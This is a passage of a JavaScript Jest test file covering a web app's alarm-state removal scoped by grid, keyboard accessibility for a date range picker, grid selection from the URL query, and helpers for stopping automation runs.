  expect(app.setFavicon).toHaveBeenCalledTimes(2);
  expect(app.updateTitle).toHaveBeenCalledTimes(2);
  expect(app.isAlarmActive()).toBe(false);
});

test('onAlarmDelete handles missing/non-matching payloads gracefully', () => {
  app.updateStatus = jest.fn();
  app.setFavicon = jest.fn();
  app.updateTitle = jest.fn();

  app.alarmStates = [
    { alarmId: 'alarm-1', nodeId: 'node-1', status: 'alarm' },
  ];

  app.onAlarmDelete(null);
  app.onAlarmDelete({});
  app.onAlarmDelete('');
  app.onAlarmDelete({ alarmId: 'alarm-nonexistent' });

  expect(app.alarmStates).toHaveLength(1);
  expect(app.updateStatus).not.toHaveBeenCalled();
});

test('onAlarmDelete scopes deletion by gridId when specified', () => {
  app.updateStatus = jest.fn();
  app.setFavicon = jest.fn();
  app.updateTitle = jest.fn();

  app.alarmStates = [
    { alarmId: 'shared-alarm', nodeId: 'node-1', status: 'alarm', gridId: '' },
    { alarmId: 'shared-alarm', nodeId: 'node-2', status: 'alarm', gridId: 'subgrid1' },
  ];

  // Deleting for local grid should only delete local alarm
  app.onAlarmDelete({ alarmId: 'shared-alarm', gridId: '' });

  expect(app.alarmStates).toEqual([
    { alarmId: 'shared-alarm', nodeId: 'node-2', status: 'alarm', gridId: 'subgrid1' },
  ]);

  // Deleting for subgrid1 should delete subgrid1 alarm
  app.onAlarmDelete({ alarmId: 'shared-alarm', gridId: 'subgrid1' });
  expect(app.alarmStates).toEqual([]);
});

describe('applyDateRangePickerA11y', () => {
  const jq = require('./external/jquery-4.0.0.min.js');
  let original$, origRects, picker, $input, $c;

  const pressKey = (el, key, opts = {}) => {
    const e = jq.Event('keydown', { key, ...opts });
    jq(el).trigger(e);
    return e;
  };

  beforeEach(() => {
    original$ = global.$;
    global.$ = jq;
    // jsdom has no layout, so treat everything outside .hidden as visible
    origRects = Element.prototype.getClientRects;
    Element.prototype.getClientRects = function() { return this.closest('.hidden') ? [] : [{}]; };

    document.body.innerHTML = `
      <input id="before"><input id="dr"><button id="after">after</button>
      <div class="daterangepicker">
        <div class="ranges"><ul><li data-range-key="Today">Today</li><li data-range-key="Custom">Custom</li></ul></div>
        <div class="drp-calendar left"><div class="calendar-time"><select class="hourselect"></select><select class="minuteselect"></select></div></div>
        <div class="drp-calendar right"><div class="calendar-time"><select class="hourselect"></select></div></div>
        <div class="drp-buttons"><button class="cancelBtn">Cancel</button><button class="applyBtn">Apply</button></div>
      </div>`;
    $input = jq('#dr');
    $c = jq('.daterangepicker');
    picker = {
      container: $c,
      element: $input,
      isShowing: true,
      show: jest.fn(function() { this.isShowing = true; }),
      hide: jest.fn(function() { this.isShowing = false; }),
      keydown: jest.fn(),
    };

    $input.on('focus.daterangepicker', jq.proxy(picker.show, picker));
    $input.on('keydown.daterangepicker', jq.proxy(picker.keydown, picker));
    $c.find('.ranges').on('click.daterangepicker', 'li', e => {
      if (e.currentTarget.dataset.rangeKey !== 'Custom') picker.hide();
    });
    $c.find('.drp-calendar.left').on('change.daterangepicker', 'select', () => {
      $c.find('.drp-calendar.left .calendar-time').html('<select class="hourselect"></select><select class="minuteselect"></select>');
    });

    app.applyDateRangePickerA11y(picker);
    picker.show.mockClear();
  });

  afterEach(() => {
    global.$ = original$;
    Element.prototype.getClientRects = origRects;
    document.body.innerHTML = '';
  });

  test('should label time selects and make presets focusable buttons', () => {
    expect(_i18n.ariaPickerStartHour).toBeTruthy();
    expect($c.find('.drp-calendar.left .hourselect').attr('aria-label')).toBe(_i18n.ariaPickerStartHour);
    expect($c.find('.drp-calendar.right .hourselect').attr('aria-label')).toBe(_i18n.ariaPickerEndHour);
    expect($c.find('.ranges ul').attr('role')).toBe('none');
    $c.find('.ranges li').each((_, li) => {
      expect(li.getAttribute('tabindex')).toBe('0');
      expect(li.getAttribute('role')).toBe('button');
    });
  });

  test('should move focus into the picker on Tab from the input instead of closing it', () => {
    $input.trigger('focus');
    const e = pressKey($input, 'Tab');
    expect(e.isDefaultPrevented()).toBe(true);
    expect(document.activeElement).toBe($c.find('.ranges li')[0]);
    expect(picker.keydown).not.toHaveBeenCalled();
  });

  test('should pass other input keys, and Tab while hidden, to the library', () => {
    pressKey($input, 'Escape');
    expect(picker.keydown).toHaveBeenCalledTimes(1);

    picker.isShowing = false;
    const e = pressKey($input, 'Tab');
    expect(e.isDefaultPrevented()).toBe(false);
    expect(picker.keydown).toHaveBeenCalledTimes(2);
  });

  test('should select a preset on Enter or Space and return focus without reopening', () => {
    const today = $c.find('.ranges li')[0];
    today.focus();
    expect(pressKey(today, 'Enter').isDefaultPrevented()).toBe(true);
    expect(picker.hide).toHaveBeenCalledTimes(1);
    expect(document.activeElement).toBe($input[0]);
    expect(picker.show).not.toHaveBeenCalled();

    picker.isShowing = true;
    today.focus();
    pressKey(today, ' ');
    expect(picker.hide).toHaveBeenCalledTimes(2);
  });

  test('should keep the picker open and focus in place for the Custom preset', () => {
    const custom = $c.find('.ranges li')[1];
    custom.focus();
    pressKey(custom, 'Enter');
    expect(picker.hide).not.toHaveBeenCalled();
    expect(document.activeElement).toBe(custom);
  });

  test('should close the picker on Escape and return focus to the input', () => {
    const select = $c.find('select')[0];
    select.focus();
    expect(pressKey(select, 'Escape').isDefaultPrevented()).toBe(true);
    expect(picker.hide).toHaveBeenCalled();
    expect(document.activeElement).toBe($input[0]);
    expect(picker.show).not.toHaveBeenCalled();
  });

  test('should return to the input on Shift+Tab from the first item with the picker open', () => {
    const first = $c.find('.ranges li')[0];
    first.focus();
    expect(pressKey(first, 'Tab', { shiftKey: true }).isDefaultPrevented()).toBe(true);
    expect(document.activeElement).toBe($input[0]);
    expect(picker.hide).not.toHaveBeenCalled();
  });

  test('should close the picker on Tab from the last item and move past the input', () => {
    const apply = $c.find('.applyBtn')[0];
    apply.focus();
    expect(pressKey(apply, 'Tab').isDefaultPrevented()).toBe(true);
    expect(picker.hide).toHaveBeenCalled();
    expect(document.activeElement).toBe(document.getElementById('after'));
  });

  test('should leave Tab between middle items to the browser', () => {
    const select = $c.find('select')[0];
    select.focus();
    expect(pressKey(select, 'Tab').isDefaultPrevented()).toBe(false);
    expect(pressKey(select, 'Tab', { shiftKey: true }).isDefaultPrevented()).toBe(false);
  });

  test('should skip hidden elements when finding the last item', () => {
    $c.find('.drp-buttons').addClass('hidden');
    const lastSelect = $c.find('.drp-calendar.right select')[0];
    lastSelect.focus();
    pressKey(lastSelect, 'Tab');
    expect(picker.hide).toHaveBeenCalled();
  });

  test('should keep time select focus and label after the library re-renders it', () => {
    const minute = $c.find('.drp-calendar.left .minuteselect')[0];
    minute.focus();
    jq(minute).trigger('change');

    const rerendered = $c.find('.drp-calendar.left .minuteselect')[0];
    expect(rerendered).not.toBe(minute);
    expect(document.activeElement).toBe(rerendered);
    expect(rerendered.getAttribute('aria-label')).toBe(_i18n.ariaPickerStartMinute);
  });

  test('should not stack handlers when re-applied on each show', () => {
    app.applyDateRangePickerA11y(picker);
    app.applyDateRangePickerA11y(picker);
    pressKey($input, 'Escape');
    expect(picker.keydown).toHaveBeenCalledTimes(1);

    const today = $c.find('.ranges li')[0];
    today.focus();
    pressKey(today, 'Enter');
    expect(picker.hide).toHaveBeenCalledTimes(1);
  });
});

describe('onLocationUpdated gridId', () => {
  beforeEach(() => {
    app.checkSubgridSelectorEnabled = () => true;
    app.selectedGridId = 'sub';
  });

  test('empty gridId selects the local grid', () => {
    app.onLocationUpdated({ query: { gridId: '' } });
    expect(app.selectedGridId).toBe('');
  });

  test('missing or bare gridId leaves the selection', () => {
    app.onLocationUpdated({ query: {} });
    expect(app.selectedGridId).toBe('sub');
    app.onLocationUpdated({ query: { gridId: null } });
    expect(app.selectedGridId).toBe('sub');
  });

  test('named gridId selects that grid', () => {
    app.onLocationUpdated({ query: { gridId: 'abc' } });
    expect(app.selectedGridId).toBe('abc');
  });
});

test.each([
  ['missing', undefined, false, false],
  ['queued', { state: 'queued' }, true, false],
  ['running', { state: 'running' }, true, false],
  ['running with a stopper', { state: 'running', stoppedBy: 'admin-1' }, true, true],
  ['stopped', { state: 'stopped', stoppedBy: 'admin-1' }, false, false],
  ['succeeded', { state: 'succeeded' }, false, false],
])('a %s automation run: in flight and stopping', (_, run, inFlight, stopping) => {
  expect(app.automationRunInFlight(run)).toBe(inFlight);
  expect(app.automationRunStopping(run)).toBe(stopping);
});

test('stopAutomationRun posts the named run with the turn-off choice', async () => {
  const post = mockPapi('post', {});
  await app.stopAutomationRun('a/1', 'r 2', true);
  expect(post).toHaveBeenCalledWith('assistant/automations/a%2F1/runs/r%202/stop', { disable: true });
});

test('takeClosedStopRequests returns and removes only the runs no longer in flight', () => {
  const requested = { r1: 'Alert Triage', r2: 'Nightly' };
  expect(app.takeClosedStopRequests(requested, ['r2'])).toEqual(['Alert Triage']);
  expect(requested).toEqual({ r2: 'Nightly' });
  expect(app.takeClosedStopRequests(requested, ['r2'])).toEqual([]);
});

test('alarm:states-reset is subscribed separately from alarm:delete', async () => {
  app.socket = {};
  app.subscriptions = [];
  stubServerSettings({});
  await app.loadServerSettings();
  app.updateStatus = jest.fn();
  app.setFavicon = jest.fn();
  app.updateTitle = jest.fn();
  app.alarmStates = [
    { alarmId: 'alarm-1', nodeId: 'node-1', status: 'alarm' },
    { alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm' },
  ];

  expect(app.subscriptions['alarm:states-reset']).toEqual([app.onAlarmStatesReset]);
  expect(app.subscriptions['alarm:delete']).toEqual([app.onAlarmDelete]);

  app.subscriptions['alarm:states-reset'][0].call(app, { alarmId: 'alarm-1' });

  expect(app.alarmStates).toEqual([{ alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm' }]);
  expect(app.updateStatus).toHaveBeenCalledTimes(1);
  expect(app.setFavicon).toHaveBeenCalledTimes(1);
  expect(app.updateTitle).toHaveBeenCalledTimes(1);
});

test('onAlarmStatesReset clears only that alarm states and scopes by gridId', () => {
  app.updateStatus = jest.fn();
  app.setFavicon = jest.fn();
  app.updateTitle = jest.fn();
  app.alarmStates = [
    { alarmId: 'alarm-1', nodeId: 'node-1', status: 'alarm', gridId: '' },
    { alarmId: 'alarm-1', nodeId: 'node-2', status: 'alarm', gridId: 'subgrid1' },
    { alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm', gridId: '' },
  ];

  app.onAlarmStatesReset({ alarmId: 'alarm-1', gridId: '' });
  expect(app.alarmStates).toEqual([
    { alarmId: 'alarm-1', nodeId: 'node-2', status: 'alarm', gridId: 'subgrid1' },
    { alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm', gridId: '' },
  ]);
  expect(app.updateStatus).toHaveBeenCalledTimes(1);
  expect(app.setFavicon).toHaveBeenCalledTimes(1);
  expect(app.updateTitle).toHaveBeenCalledTimes(1);

  app.onAlarmStatesReset({ alarmId: 'alarm-1' });
  expect(app.alarmStates).toEqual([
    { alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm', gridId: '' },
  ]);
  expect(app.updateStatus).toHaveBeenCalledTimes(2);
  expect(app.setFavicon).toHaveBeenCalledTimes(2);
  expect(app.updateTitle).toHaveBeenCalledTimes(2);
});

test('onAlarmStatesReset ignores bad payloads and untouched alarms', () => {
  app.updateStatus = jest.fn();
  app.setFavicon = jest.fn();
  app.updateTitle = jest.fn();
  app.alarmStates = [
    { alarmId: 'alarm-1', nodeId: 'node-1', status: 'alarm', gridId: '' },
  ];

  app.onAlarmStatesReset(null);
  app.onAlarmStatesReset({});
  app.onAlarmStatesReset({ gridId: 'subgrid1' });
  app.onAlarmStatesReset({ alarmId: 'alarm-missing' });

  expect(app.alarmStates).toHaveLength(1);
  expect(app.updateStatus).not.toHaveBeenCalled();
  expect(app.setFavicon).not.toHaveBeenCalled();
  expect(app.updateTitle).not.toHaveBeenCalled();
});

describe('removeAlarmStates', () => {
  const originalStates = () => [
    { alarmId: 'alarm-1', nodeId: 'node-1', status: 'alarm', gridId: '' },
    { alarmId: 'alarm-1', nodeId: 'node-9', status: 'alarm' },
    { alarmId: 'alarm-1', nodeId: 'node-2', status: 'alarm', gridId: 'subgrid1' },
    { alarmId: 'alarm-1', nodeId: 'node-3', status: 'alarm', gridId: 'subgrid2' },
    { alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm', gridId: 'subgrid1' },
  ];

  beforeEach(() => {
    app.updateStatus = jest.fn();
    app.setFavicon = jest.fn();
    app.updateTitle = jest.fn();
    app.alarmStates = originalStates();
  });

  test('missing alarmId removes nothing', () => {
    app.removeAlarmStates();
    app.removeAlarmStates('');
    app.removeAlarmStates(null, 'subgrid1');
    expect(app.alarmStates).toEqual(originalStates());
    expect(app.updateStatus).not.toHaveBeenCalled();
  });

  test('undefined or null gridId clears the alarm from every grid', () => {
    app.removeAlarmStates('alarm-1');
    expect(app.alarmStates).toEqual([
      { alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm', gridId: 'subgrid1' },
    ]);
    expect(app.updateStatus).toHaveBeenCalledTimes(1);

    app.alarmStates = originalStates();
    app.removeAlarmStates('alarm-1', null);
    expect(app.alarmStates).toEqual([
      { alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm', gridId: 'subgrid1' },
    ]);
    expect(app.updateStatus).toHaveBeenCalledTimes(2);
  });

  test('empty gridId clears only the local grid', () => {
    app.removeAlarmStates('alarm-1', '');
    expect(app.alarmStates).toEqual([
      { alarmId: 'alarm-1', nodeId: 'node-2', status: 'alarm', gridId: 'subgrid1' },
      { alarmId: 'alarm-1', nodeId: 'node-3', status: 'alarm', gridId: 'subgrid2' },
      { alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm', gridId: 'subgrid1' },
    ]);
    expect(app.updateStatus).toHaveBeenCalledTimes(1);
  });

  test('named gridId clears only that subgrid', () => {
    app.removeAlarmStates('alarm-1', 'subgrid1');
    expect(app.alarmStates).toEqual([
      { alarmId: 'alarm-1', nodeId: 'node-1', status: 'alarm', gridId: '' },
      { alarmId: 'alarm-1', nodeId: 'node-9', status: 'alarm' },
      { alarmId: 'alarm-1', nodeId: 'node-3', status: 'alarm', gridId: 'subgrid2' },
      { alarmId: 'alarm-2', nodeId: 'node-1', status: 'alarm', gridId: 'subgrid1' },
    ]);
    expect(app.updateStatus).toHaveBeenCalledTimes(1);
  });

  test('no-op when the alarm has no states on the target grid', () => {
    app.removeAlarmStates('alarm-missing', 'subgrid1');
    app.removeAlarmStates('alarm-2', 'subgrid2');
    expect(app.alarmStates).toEqual(originalStates());
    expect(app.updateStatus).not.toHaveBeenCalled();
  });
});
